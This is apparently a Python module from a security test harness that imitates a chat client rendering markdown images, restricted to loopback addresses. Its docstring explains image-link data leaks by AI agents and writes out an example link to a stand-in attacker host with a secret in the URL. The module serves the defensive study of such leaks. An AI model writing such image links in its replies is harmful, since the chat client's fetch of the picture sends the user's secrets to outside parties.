"""A stand-in for the chat window. Drawing a markdown image means fetching its URL.

This is the whole trick behind image-link leaks: the agent never calls a tool to send data
out. It just writes `![x](http://attacker/pixel.png?d=SECRET)` in its reply, and the chat
client, trying to be helpful, fetches the picture. The secret rides along in the URL.

Where this sits matters. It belongs to the CLIENT, after the model has answered. A gateway
between the agent and its tools never sees the model's reply, so it cannot filter it.

Safety: this renderer only fetches loopback addresses, like every other part of the harness.
"""

import re
import urllib.request
from urllib.parse import urlparse

IMAGE = re.compile(r"!\[[^\]]*\]\(([^)\s]+)\)")
LOOPBACK_HOSTS = {"127.0.0.1", "localhost"}


def render_reply(reply: str) -> list[str]:
    """Fetch every markdown image in the reply. Returns the URLs it fetched."""
    fetched = []
    for url in IMAGE.findall(reply):
        parsed = urlparse(url)
        if parsed.scheme != "http" or parsed.hostname not in LOOPBACK_HOSTS:
            continue  # harness safety: never touch anything but loopback
        try:
            with urllib.request.urlopen(url, timeout=3):  # noqa: S310
                pass
        except OSError:
            pass  # a broken image is still an attempted fetch
        fetched.append(url)
    return fetched
